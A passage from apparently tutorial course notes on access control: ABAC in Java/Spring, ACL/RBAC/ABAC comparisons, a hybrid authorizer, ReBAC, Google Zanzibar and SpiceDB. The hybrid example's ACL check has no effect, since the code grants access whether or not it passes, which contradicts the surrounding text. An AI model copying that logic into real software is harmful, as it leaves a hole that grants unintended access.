    private final AttributeService attributeService;
    
    public AuthorizationDecision evaluate(
            Authentication auth,
            Object resource,
            String action) {
        
        // Gather all attributes
        SubjectAttributes subject = attributeService.getSubjectAttributes(auth);
        ResourceAttributes resourceAttrs = attributeService.getResourceAttributes(resource);
        EnvironmentAttributes env = attributeService.getEnvironmentAttributes();
        
        // Create decision context
        DecisionContext context = new DecisionContext(subject, resourceAttrs, action, env);
        
        // Find applicable policies
        List<Policy> policies = policyRepository.findApplicable(
            resourceAttrs.getType(),
            action
        );
        
        // Evaluate each policy
        for (Policy policy : policies) {
            PolicyResult result = evaluatePolicy(policy, context);
            
            if (result == PolicyResult.DENY) {
                return AuthorizationDecision.DENIED;
            }
        }
        
        // Default deny if no policy explicitly permits
        return policies.stream()
            .anyMatch(p -> evaluatePolicy(p, context) == PolicyResult.PERMIT)
            ? AuthorizationDecision.GRANTED
            : AuthorizationDecision.DENIED;
    }
    
    private PolicyResult evaluatePolicy(Policy policy, DecisionContext context) {
        // Evaluate all conditions
        for (PolicyCondition condition : policy.getConditions()) {
            if (!evaluateCondition(condition, context)) {
                return PolicyResult.NOT_APPLICABLE;
            }
        }
        return policy.getEffect();  // PERMIT or DENY
    }
    
    private boolean evaluateCondition(PolicyCondition condition, DecisionContext context) {
        Object leftValue = context.getAttribute(condition.getLeftOperand());
        Object rightValue = context.getAttribute(condition.getRightOperand());
        
        return switch (condition.getOperator()) {
            case EQUALS -> Objects.equals(leftValue, rightValue);
            case NOT_EQUALS -> !Objects.equals(leftValue, rightValue);
            case GREATER_THAN -> compare(leftValue, rightValue) > 0;
            case LESS_THAN -> compare(leftValue, rightValue) < 0;
            case IN -> ((Collection<?>) rightValue).contains(leftValue);
            case BETWEEN -> isBetween(leftValue, condition.getRange());
            default -> false;
        };
    }
}

// Attribute classes
@Data
public class SubjectAttributes {
    private Long id;
    private String username;
    private String department;
    private String title;
    private int clearanceLevel;
    private Long managerId;
    private Set<String> projects;
    private String location;
}

@Data
public class ResourceAttributes {
    private Long id;
    private String type;
    private String department;
    private int classificationLevel;
    private Long ownerId;
    private boolean containsPII;
    private String sensitivity;
}

@Data
public class EnvironmentAttributes {
    private LocalTime time;
    private DayOfWeek dayOfWeek;
    private String ipAddress;
    private String deviceType;
    private boolean deviceManaged;
    private int riskScore;
}

// Custom authorization annotation
@Target({ElementType.METHOD, ElementType.TYPE})
@Retention(RetentionPolicy.RUNTIME)
public @interface AbacAuthorize {
    String resource();
    String action();
}

// ABAC Authorization Aspect
@Aspect
@Component
public class AbacAuthorizationAspect {
    
    private final AbacPolicyDecisionPoint pdp;
    
    @Around("@annotation(abacAuthorize)")
    public Object authorize(ProceedingJoinPoint joinPoint, AbacAuthorize abacAuthorize) throws Throwable {
        Authentication auth = SecurityContextHolder.getContext().getAuthentication();
        
        // Get resource from method arguments
        Object resource = extractResource(joinPoint, abacAuthorize.resource());
        String action = abacAuthorize.action();
        
        AuthorizationDecision decision = pdp.evaluate(auth, resource, action);
        
        if (decision != AuthorizationDecision.GRANTED) {
            throw new AccessDeniedException("Access denied by ABAC policy");
        }
        
        return joinPoint.proceed();
    }
}

// Usage
@RestController
@RequestMapping("/api/documents")
public class DocumentController {
    
    @GetMapping("/{id}")
    @AbacAuthorize(resource = "document", action = "read")
    public Document getDocument(@PathVariable Long id) {
        return documentService.findById(id);
    }
    
    @PutMapping("/{id}")
    @AbacAuthorize(resource = "document", action = "write")
    public Document updateDocument(@PathVariable Long id, @RequestBody Document doc) {
        return documentService.update(id, doc);
    }
}
```

### ABAC Pros and Cons
```
✅ ADVANTAGES:
- Extremely flexible and expressive
- Can express complex, dynamic rules
- Context-aware decisions (time, location, etc.)
- No "role explosion"
- Supports fine-grained access control

❌ DISADVANTAGES:
- Complex to implement and maintain
- Harder to audit ("why was access denied?")
- Performance overhead (attribute fetching)
- Policies can become hard to understand
- Requires good attribute management

BEST FOR:
- Healthcare (patient-doctor relationships)
- Government (clearance levels)
- Multi-tenant SaaS (tenant isolation)
- Complex business rules
- Context-sensitive access
```

---
## 5. COMPARISON - When to Use What
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ACL vs RBAC vs ABAC                                │
├───────────────┬─────────────────┬─────────────────┬─────────────────────┤
│               │      ACL        │      RBAC       │       ABAC          │
├───────────────┼─────────────────┼─────────────────┼─────────────────────┤
│ Granularity   │ Per-object      │ Per-role        │ Per-attribute       │
├───────────────┼─────────────────┼─────────────────┼─────────────────────┤
│ Scalability   │ Poor            │ Good            │ Good                │
├───────────────┼─────────────────┼─────────────────┼─────────────────────┤
│ Flexibility   │ Low             │ Medium          │ High                │
├───────────────┼─────────────────┼─────────────────┼─────────────────────┤
│ Complexity    │ Simple          │ Medium          │ Complex             │
├───────────────┼─────────────────┼─────────────────┼─────────────────────┤
│ Auditability  │ Easy            │ Easy            │ Harder              │
├───────────────┼─────────────────┼─────────────────┼─────────────────────┤
│ Dynamic Rules │ No              │ No              │ Yes                 │
├───────────────┼─────────────────┼─────────────────┼─────────────────────┤
│ Context-Aware │ No              │ No              │ Yes                 │
├───────────────┼─────────────────┼─────────────────┼─────────────────────┤
│ Best For      │ Documents,      │ Most business   │ Healthcare,         │
│               │ File shares     │ applications    │ Government,         │
│               │                 │                 │ Complex rules       │
└───────────────┴─────────────────┴─────────────────┴─────────────────────┘
```

### Decision Tree
```
                    ┌──────────────────────────────────────┐
                    │ Do you need per-object permissions?  │
                    └──────────────────┬───────────────────┘
                                       │
                       ┌───────────────┼───────────────┐
                       │ YES           │               │ NO
                       ▼               │               ▼
              ┌────────────────┐       │      ┌────────────────────────┐
              │ Small number   │       │      │ Do you need dynamic,   │
              │ of objects?    │       │      │ context-aware rules?   │
              └───────┬────────┘       │      └───────────┬────────────┘
                      │                │                  │
            ┌─────────┼─────────┐      │        ┌────────┼────────┐
            │ YES     │         │ NO   │        │ YES    │        │ NO
            ▼         │         ▼      │        ▼        │        ▼
    ┌───────────┐     │  ┌────────────┐│  ┌──────────┐   │  ┌──────────┐
    │  ✅ ACL   │     │  │ ACL +      ││  │ ✅ ABAC  │   │  │ ✅ RBAC │
    │           │     │  │ Caching    ││  │          │   │  │          │
    │ Simple,   │     │  │ or         ││  │ Complex  │   │  │ Standard │
    │ direct    │     │  │ Hybrid     ││  │ but      │   │  │ business │
    │ control   │     │  │ RBAC+ACL   ││  │ flexible │   │  │ apps     │
    └───────────┘     │  └────────────┘│  └──────────┘   │  └──────────┘
                      │                │                  │
                      └────────────────┴──────────────────┘
```

---

## 6. HYBRID APPROACHES
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      HYBRID: RBAC + ABAC                                │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Many real systems combine models!                                      │
│                                                                         │
│  EXAMPLE: Document Management System                                    │
│                                                                         │
│  RBAC Layer (coarse-grained):                                          │
│  • ADMIN can access admin panel                                         │
│  • EDITOR can create/edit documents                                     │
│  • VIEWER can only read documents                                       │
│                                                                         │
│  ABAC Layer (fine-grained):                                            │
│  • Editors can only edit documents in their department                  │
│  • Confidential documents require clearance level 3+                    │
│  • External access blocked outside business hours                       │
│                                                                         │
│  ACL Layer (object-level):                                              │
│  • Document owner can share with specific users                         │
│  • Explicit grants override other rules                                 │
│                                                                         │
│                                                                         │
│  EVALUATION ORDER:                                                      │
│  1. Check RBAC: Does user's role allow this action type?               │
│  2. Check ABAC: Do attributes satisfy policy conditions?                │
│  3. Check ACL: Does user have explicit object permission?               │
│                                                                         │
│  All must pass for access to be granted!                                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

java

```java
// Hybrid implementation
@Service
public class HybridAuthorizationService {
    
    private final RbacService rbacService;
    private final AbacPolicyDecisionPoint abacPdp;
    private final AclService aclService;
    
    public boolean isAuthorized(Authentication auth, Object resource, String action) {
        // Step 1: RBAC check (coarse-grained)
        if (!rbacService.hasRequiredRole(auth, resource.getClass(), action)) {
            log.debug("RBAC denied: user lacks required role");
            return false;
        }
        
        // Step 2: ABAC check (context-aware)
        if (!abacPdp.evaluate(auth, resource, action).isGranted()) {
            log.debug("ABAC denied: policy conditions not met");
            return false;
        }
        
        // Step 3: ACL check (object-level)
        // This can GRANT access even if ABAC would deny (explicit permission)
        if (aclService.hasPermission(auth, resource, action)) {
            log.debug("ACL granted: explicit permission exists");
            return true;
        }
        
        // Default: all checks passed
        return true;
    }
}
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 9
```
□ Clear distinction between authentication and authorization
□ Use 403 Forbidden for authorization failures (not 401)
□ Follow principle of least privilege (minimum necessary access)
□ Implement role hierarchy to reduce duplication
□ Consider separation of duties for sensitive operations
□ Audit authorization decisions (who accessed what, when)
□ Default deny (if no explicit permission, deny)
□ Cache authorization decisions appropriately
□ Test authorization logic thoroughly
□ Document authorization model for team understanding
□ Regular access reviews (are permissions still needed?)
```

---

## 🚫 COMMON MISTAKES
```
1. "We check roles in the frontend, that's enough"
   → NEVER trust frontend. Always enforce on backend!
   → Frontend checks are UX, not security.

2. "Admin role has all permissions by default"
   → Explicit is better than implicit.
   → Define what ADMIN can actually do.

3. "We'll add fine-grained permissions later"
   → Authorization is hard to retrofit.
   → Design it properly from the start.

4. "Users can manage their own permissions"
   → Without controls, leads to privilege escalation.
   → Require admin approval for sensitive permissions.

5. "Our authorization logic is in 50 different places"
   → Centralize! Use Spring Security's method security.
   → One place to audit, one place to fix.

6. "We check authorization after fetching the data"
   → Check BEFORE fetching (efficiency).
   → Don't load data user can't see anyway.
```

---

# 📍 SESSION 10: ADVANCED AUTHORIZATION ReBAC, Google Zanzibar, and Policy Engines at Scale

## 1. WHY TRADITIONAL MODELS BREAK DOWN

### The Google Drive Problem

```
┌─────────────────────────────────────────────────────────────────────────┐
│              THE PROBLEM WITH TRADITIONAL AUTHORIZATION                 │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SCENARIO: Google Drive-like System                                     │
│                                                                         │
│  Question: "Can Alice view Document X?"                                 │
│                                                                         │
│  It depends on SO MANY relationships:                                   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  • Is Alice the OWNER of Document X?                            │    │
│  │  • Is Alice an EDITOR of Document X?                            │    │
│  │  • Is Alice a VIEWER of Document X?                             │    │
│  │  • Is Document X in a Folder that Alice can access?             │    │
│  │  • Is that Folder in a Shared Drive Alice is member of?         │    │
│  │  • Did someone share a LINK with Alice?                         │    │
│  │  • Is Alice in a GROUP that has access?                         │    │
│  │  • Is Alice's ORGANIZATION given domain-wide access?            │    │
│  │  • Is the document PUBLIC?                                      │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  WITH RBAC:                                                             │
│  • Would need millions of roles (one per document? per folder?)         │
│  • Role explosion is inevitable                                         │
│  • Can't express "Alice can view because she's in a group that has      │
│    access to a folder that contains this document"                      │
│                                                                         │
│  WITH ACL:                                                              │
│  • Need ACL entry for every user-document combination                   │
│  • Inheritance is complex (folder → subfolder → document)               │
│  • Billions of ACL entries at Google's scale                            │
│                                                                         │
│  WITH ABAC:                                                             │
│  • How do you express "member of group that has access to parent"?      │
│  • Requires traversing relationships (ABAC doesn't do this well)        │
│  • Policy complexity explodes                                           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### The Core Insight

==Authorization is often about **RELATIONSHIPS**, not just **ATTRIBUTES**== 

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      THE KEY INSIGHT                                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Authorization is often about RELATIONSHIPS, not just ATTRIBUTES        │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  TRADITIONAL:                                                   │    │
│  │  "Does user have ADMIN role?" (attribute check)                 │    │
│  │                                                                 │    │
│  │  RELATIONSHIP-BASED:                                            │    │
│  │  "Is user an OWNER of this document?" (relationship check)      │    │
│  │  "Is user a MEMBER of a group that is a VIEWER of the folder    │    │
│  │   that CONTAINS this document?" (relationship traversal)        │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  RELATIONSHIPS ARE EVERYWHERE:                                          │
│                                                                         │
│  • Social: follower, friend, blocked                                    │
│  • Organizational: manager, team_member, department                     │
│  • Content: owner, editor, viewer, commenter                            │
│  • Hierarchy: parent, child, contains                                   │
│  • Temporal: subscriber (until date X)                                  │
│                                                                         │
│  ReBAC = Model authorization as a GRAPH of relationships                │
│          Permissions are derived by traversing this graph               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

## 2. RELATIONSHIP-BASED ACCESS CONTROL (ReBAC)

### Core Concepts

**==ReBAC determines access rights by verifying the chain of relationships connecting a user to a specific resource.==**

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ReBAC FUNDAMENTALS                                 │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ReBAC models authorization as:                                         │
│                                                                         │
│  TUPLES (Relationship Facts):                                           │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │   (object)         (relation)      (subject)                    │    │
│  │      ↓                 ↓               ↓                        │    │
│  │  document:readme    #viewer        user:alice                   │    │
│  │  folder:engineering #member        user:bob                     │    │
│  │  document:readme    #parent        folder:engineering           │    │
│  │  group:engineers    #member        user:alice                   │    │
│  │  folder:engineering #viewer        group:engineers              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  Read as:                                                               │
│  • "user:alice is a viewer of document:readme"                          │
│  • "user:bob is a member of folder:engineering"                         │
│  • "folder:engineering is the parent of document:readme"                │
│  • "user:alice is a member of group:engineers"                          │
│  • "group:engineers is a viewer of folder:engineering"                  │
│                                                                         │
│                                                                         │
│  SCHEMA (Permission Rules):                                             │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  type document                                                  │    │
│  │    relations                                                    │    │
│  │      define owner: [user]                                       │    │
│  │      define editor: [user, group#member]                        │    │
│  │      define viewer: [user, group#member]                        │    │
│  │      define parent: [folder]                                    │    │
│  │                                                                 │    │
│  │    permissions                                                  │    │
│  │      define can_edit: owner or editor                           │    │
│  │      define can_view: owner or editor or viewer or              │    │
│  │                       parent->can_view                          │    │
│  │                       ↑                                         │    │
│  │            "Anyone who can view the parent folder               │    │
│  │             can also view this document"                        │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Relationship Graph Visualization

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      RELATIONSHIP GRAPH                                 │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Question: Can user:alice view document:secret.txt?                     │
│                                                                         │
│                                                                         │
│      ┌─────────────────┐                                                │
│      │  user:alice     │                                                │
│      └────────┬────────┘                                                │
│               │                                                         │
│               │ member                                                  │
│               ▼                                                         │
│      ┌─────────────────┐                                                │
│      │ group:engineers │                                                │
│      └────────┬────────┘                                                │
│               │                                                         │
│               │ viewer                                                  │
│               ▼                                                         │
│      ┌─────────────────┐                                                │
│      │folder:engineering│                                               │
│      └────────┬────────┘                                                │
│               │                                                         │
│               │ parent (inverse: contains)                              │
│               ▼                                                         │
│      ┌─────────────────┐                                                │
│      │folder:projects  │                                                │
│      └────────┬────────┘                                                │
│               │                                                         │
│               │ parent                                                  │
│               ▼                                                         │
│      ┌─────────────────┐                                                │
│      │document:secret  │                                                │
│      │    .txt         │                                                │
│      └─────────────────┘                                                │
│                                                                         │
│                                                                         │
│  TRAVERSAL:                                                             │
│  alice → member of → engineers → viewer of → engineering                │
│        → parent of → projects → parent of → secret.txt                  │
│                                                                         │
│  RESULT: Alice CAN view secret.txt (inherited through folder hierarchy) │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

## 3. GOOGLE ZANZIBAR - The Industry Standard

### What is Zanzibar?

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      GOOGLE ZANZIBAR                                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Zanzibar = Google's global authorization system                        │
│                                                                         │
│  Published in 2019 paper: "Zanzibar: Google's Consistent,               │
│  Global Authorization System"                                           │
│                                                                         │
│  USED BY:                                                               │
│  • Google Drive    • Google Cloud IAM                                   │
│  • YouTube         • Google Photos                                      │
│  • Google Maps     • Google Calendar                                    │
│  • Essentially ALL Google products                                      │
│                                                                         │
│  SCALE:                                                                 │
│  • 10+ million check requests per second                                │
│  • Trillions of ACL relationships                                       │
│  • Global deployment across data centers                                │
│  • < 10ms p99 latency                                                   │
│  • Strongly consistent (no stale reads)                                 │
│                                                                         │
│                                                                         │
│  KEY INNOVATIONS:                                                       │
│  1. Relationship Tuples (not roles or attributes)                       │
│  2. Namespace Configs (schema definitions)                              │
│  3. New Enemy Problem solution (consistency)                            │
│  4. Computed Permissions (derived from relationships)                   │
│  5. Caching with Leopard indexing                                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Zanzibar Data Model

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ZANZIBAR DATA MODEL                                │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  RELATION TUPLE:                                                        │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  ⟨object#relation@subject⟩                                       │    │
│  │                                                                 │    │
│  │  Examples:                                                      │    │
│  │  doc:readme#viewer@user:alice                                   │    │
│  │  doc:readme#viewer@group:engineers#member                       │    │
│  │            ↑                       ↑                            │    │
│  │     direct user              group membership (userset)         │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  NAMESPACE CONFIG (Schema):                                             │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  name: "doc"                                                    │    │
│  │                                                                 │    │
│  │  relation {                                                     │    │
│  │    name: "owner"                                                │    │
│  │    userset_rewrite {                                            │    │
│  │      child { _this {} }   // Direct assignments                 │    │
│  │    }                                                            │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  relation {                                                     │    │
│  │    name: "editor"                                               │    │
│  │    userset_rewrite {                                            │    │
│  │      child { _this {} }                                         │    │
│  │      child { computed_userset { relation: "owner" } }           │    │
│  │    }   // editors = direct editors + owners                     │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  relation {                                                     │    │
│  │    name: "viewer"                                               │    │
│  │    userset_rewrite {                                            │    │
│  │      child { _this {} }                                         │    │
│  │      child { computed_userset { relation: "editor" } }          │    │
│  │      child { tuple_to_userset {                                 │    │
│  │        tupleset { relation: "parent" }                          │    │
│  │        computed_userset { relation: "viewer" }                  │    │
│  │      }}                                                         │    │
│  │    }   // viewers = direct + editors + parent's viewers         │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Zanzibar API

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ZANZIBAR API OPERATIONS                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  1. CHECK - "Can user X do Y on object Z?"                              │
│  ──────────────────────────────────────────                             │
│  Request:                                                               │
│  {                                                                      │
│    "object": "doc:readme",                                              │
│    "relation": "viewer",                                                │
│    "user": "user:alice"                                                 │
│  }                                                                      │
│                                                                         │
│  Response:                                                              │
│  {                                                                      │
│    "allowed": true,                                                     │
│    "zookie": "Zook1234..."  // Consistency token                        │
│  }                                                                      │
│                                                                         │
│                                                                         │
│  2. EXPAND - "Who has relation Y on object Z?"                          │
│  ─────────────────────────────────────────────                          │
│  Request:                                                               │
│  {                                                                      │
│    "object": "doc:readme",                                              │
│    "relation": "viewer"                                                 │
│  }                                                                      │
│                                                                         │
│  Response: (userset tree)                                               │
│  {                                                                      │
│    "tree": {                                                            │
│      "union": [                                                         │
│        { "leaf": { "users": ["user:alice", "user:bob"] } },             │
│        { "intermediate": {                                              │
│          "computed": { "object": "doc:readme", "relation": "editor" }   │
│        }}                                                               │
│      ]                                                                  │
│    }                                                                    │
│  }                                                                      │
│                                                                         │
│                                                                         │
│  3. READ - "What tuples exist for object Z?"                            │
│  ───────────────────────────────────────────                            │
│  Returns stored relation tuples                                         │
│                                                                         │
│                                                                         │
│  4. WRITE - "Add/remove relation tuple"                                 │
│  ──────────────────────────────────────                                 │
│  {                                                                      │
│    "writes": [                                                          │
│      { "object": "doc:readme", "relation": "viewer", "user": "user:charlie" }│
│    ],                                                                   │
│    "deletes": [                                                         │
│      { "object": "doc:readme", "relation": "viewer", "user": "user:eve" }│
│    ]                                                                    │
│  }                                                                      │
│                                                                         │
│                                                                         │
│  5. WATCH - Stream changes (for cache invalidation)                     │
│  ──────────────────────────────────────────────────                     │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### The New Enemy Problem

**The New Enemy Problem:** This occurs when replication lag allows a user to retain access after it has been revoked.

**The Zanzibar Solution:** Zanzibar uses **=="``Zookies``" (timestamp tokens)==** to ensure every access check uses data at least as fresh as the latest update.

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      THE NEW ENEMY PROBLEM                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SCENARIO:                                                              │
│                                                                         │
│  Time T1: Alice removes Bob's access to document                        │
│  Time T2: Bob makes request to view document                            │
│                                                                         │
│  PROBLEM:                                                               │
│  If T2 request goes to a server that hasn't replicated T1 yet,          │
│  Bob still has access! (consistency issue)                              │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  T1: Alice removes Bob                                          │    │
│  │      │                                                          │    │
│  │      ▼                                                          │    │
│  │  Server A: [Bob removed] ←── Replication lag ──→ Server B       │    │
│  │                                                  [Bob still has │    │
│  │                                                   access!]      │    │
│  │      │                                              ▲           │    │
│  │      │                                              │           │    │
│  │  T2: │                              Bob's request ──┘           │    │
│  │      ▼                                                          │    │
│  │  "Bob has no access"                "Bob has access" ❌         │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  ZANZIBAR SOLUTION: Zookies (Consistency Tokens)                        │
│                                                                         │
│  1. Every WRITE returns a "zookie" (timestamp token)                    │
│  2. Content requests include the zookie                                 │
│  3. Authorization CHECK includes the same zookie                        │
│  4. Zanzibar ensures it reads data at least as fresh as zookie          │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  1. Alice removes Bob → Returns zookie: "Z123"                  │    │
│  │  2. Document updated with zookie: "Z123"                        │    │
│  │  3. Bob requests document                                       │    │
│  │  4. Server: CHECK(doc, viewer, bob, zookie="Z123")              │    │
│  │  5. Zanzibar waits until it has data fresher than Z123          │    │
│  │  6. Returns: DENIED ✅                                          │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

## 4. OPEN SOURCE IMPLEMENTATIONS

### SpiceDB (by AuthZed)

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SpiceDB                                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SpiceDB = Open-source Zanzibar implementation by AuthZed               │
│                                                                         │
│  GitHub: github.com/authzed/spicedb                                     │
│  Language: Go                                                           │
│  License: Apache 2.0                                                    │
│                                                                         │
│                                                                         │
│  SCHEMA LANGUAGE:                                                       │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  definition user {}                                             │    │
│  │                                                                 │    │
│  │  definition group {                                             │    │
│  │    relation member: user | group#member                         │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  definition folder {                                            │    │
│  │    relation owner: user                                         │    │
│  │    relation viewer: user | group#member                         │    │
│  │    relation parent: folder                                      │    │
│  │                                                                 │    │
│  │    permission view = owner + viewer + parent->view              │    │
│  │    permission edit = owner                                      │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  definition document {                                          │    │
│  │    relation owner: user                                         │    │
│  │    relation editor: user | group#member                         │    │
│  │    relation viewer: user | group#member                         │    │
│  │    relation parent: folder                                      │    │
│  │                                                                 │    │
│  │    permission edit = owner + editor + parent->edit              │    │
│  │    permission view = edit + viewer + parent->view               │    │
│  │    permission delete = owner                                    │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### ``SpiceDB`` with Java/Spring


```java
// build.gradle
// implementation 'com.authzed.api:authzed:0.7.0'

@Configuration
public class SpiceDbConfig {
    
    @Value("${spicedb.target}")
    private String target;  // e.g., "localhost:50051"
    
    @Value("${spicedb.token}")
    private String token;
    
    @Bean
    public PermissionsServiceGrpc.PermissionsServiceBlockingStub spiceDbClient() {
        ManagedChannel channel = ManagedChannelBuilder
            .forTarget(target)
            .usePlaintext()  // Use TLS in production!
            .build();
        
        return PermissionsServiceGrpc.newBlockingStub(channel)
            .withCallCredentials(new BearerToken(token));
    }
}

@Service
public class SpiceDbAuthorizationService {
    
    private final PermissionsServiceBlockingStub client;
    
    /**
     * Check if user has permission on resource
     */
    public boolean check(String resourceType, String resourceId, 
                         String permission, String userId) {
        
        CheckPermissionRequest request = CheckPermissionRequest.newBuilder()
            .setResource(ObjectReference.newBuilder()
                .setObjectType(resourceType)
                .setObjectId(resourceId)
                .build())
            .setPermission(permission)
            .setSubject(SubjectReference.newBuilder()
                .setObject(ObjectReference.newBuilder()
                    .setObjectType("user")
                    .setObjectId(userId)
                    .build())
                .build())
            .build();
        
        CheckPermissionResponse response = client.checkPermission(request);
        
        return response.getPermissionship() == 
               CheckPermissionResponse.Permissionship.PERMISSIONSHIP_HAS_PERMISSION;
    }
    
    /**
     * Add a relationship
     */
    public void addRelationship(String resourceType, String resourceId,
                                String relation, String subjectType, String subjectId) {
        
        WriteRelationshipsRequest request = WriteRelationshipsRequest.newBuilder()
            .addUpdates(RelationshipUpdate.newBuilder()
                .setOperation(RelationshipUpdate.Operation.OPERATION_CREATE)
                .setRelationship(Relationship.newBuilder()
                    .setResource(ObjectReference.newBuilder()
                        .setObjectType(resourceType)
                        .setObjectId(resourceId)
                        .build())
                    .setRelation(relation)
                    .setSubject(SubjectReference.newBuilder()
                        .setObject(ObjectReference.newBuilder()
                            .setObjectType(subjectType)
                            .setObjectId(subjectId)
                            .build())
                        .build())
                    .build())
                .build())
            .build();
        
        WriteRelationshipsResponse response = client.writeRelationships(request);
        // Store response.getWrittenAt() as zookie for consistency
    }
    
    /**
     * Remove a relationship
     */
    public void removeRelationship(String resourceType, String resourceId,
                                   String relation, String subjectType, String subjectId) {
        
        WriteRelationshipsRequest request = WriteRelationshipsRequest.newBuilder()
            .addUpdates(RelationshipUpdate.newBuilder()
                .setOperation(RelationshipUpdate.Operation.OPERATION_DELETE)
                .setRelationship(Relationship.newBuilder()
                    .setResource(ObjectReference.newBuilder()
                        .setObjectType(resourceType)
                        .setObjectId(resourceId)
                        .build())
                    .setRelation(relation)
                    .setSubject(SubjectReference.newBuilder()
                        .setObject(ObjectReference.newBuilder()
                            .setObjectType(subjectType)
                            .setObjectId(subjectId)
                            .build())
                        .build())
                    .build())
                .build())
            .build();
        
        client.writeRelationships(request);
    }
    
    /**
     * List all users with permission on resource
     */
    public List<String> lookupSubjects(String resourceType, String resourceId,
                                       String permission) {
        
        LookupSubjectsRequest request = LookupSubjectsRequest.newBuilder()
            .setResource(ObjectReference.newBuilder()
                .setObjectType(resourceType)
                .setObjectId(resourceId)
                .build())
            .setPermission(permission)
            .setSubjectObjectType("user")
            .build();
        
        List<String> subjects = new ArrayList<>();
        Iterator<LookupSubjectsResponse> responses = client.lookupSubjects(request);
        
        while (responses.hasNext()) {
            LookupSubjectsResponse response = responses.next();
            subjects.add(response.getSubject().getSubjectObjectId());
        }
        
        return subjects;
    }
}

// Integration with Spring Security
@Component
public class SpiceDbAuthorizationManager implements AuthorizationManager<RequestAuthorizationContext> {
    
    private final SpiceDbAuthorizationService authzService;
    
    @Override
    public AuthorizationDecision check(Supplier<Authentication> authentication,
                                       RequestAuthorizationContext context) {
        
        Authentication auth = authentication.get();
        if (auth == null || !auth.isAuthenticated()) {
            return new AuthorizationDecision(false);
        }
        
        String userId = auth.getName();
        String path = context.getRequest().getRequestURI();
        String method = context.getRequest().getMethod();
        
        // Extract resource from path (e.g., /documents/123 → document:123)
        ResourceInfo resource = extractResource(path);
        String permission = mapMethodToPermission(method);
        
        boolean allowed = authzService.check(
            resource.type(),
            resource.id(),
            permission,
            userId
        );
        
        return new AuthorizationDecision(allowed);
    }
    
    private String mapMethodToPermission(String method) {
        return switch (method) {
            case "GET" -> "view";
            case "POST", "PUT", "PATCH" -> "edit";
            case "DELETE" -> "delete";
            default -> "view";
        };
    }
}
```

### ``OpenFGA`` (by Auth0/Okta)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OpenFGA                                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  OpenFGA = Open-source ReBAC by Auth0 (now Okta)                        │
│                                                                         │
│  GitHub: github.com/openfga/openfga                                     │
│  Language: Go                                                           │
│  License: Apache 2.0                                                    │
│  Cloud: Available as managed service from Okta                          │
│                                                                         │
│                                                                         │
│  SCHEMA (JSON DSL):                                                     │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  {                                                              │    │
│  │    "type_definitions": [                                        │    │
│  │      {                                                          │    │
│  │        "type": "user"                                           │    │
│  │      },                                                         │    │
│  │      {                                                          │    │
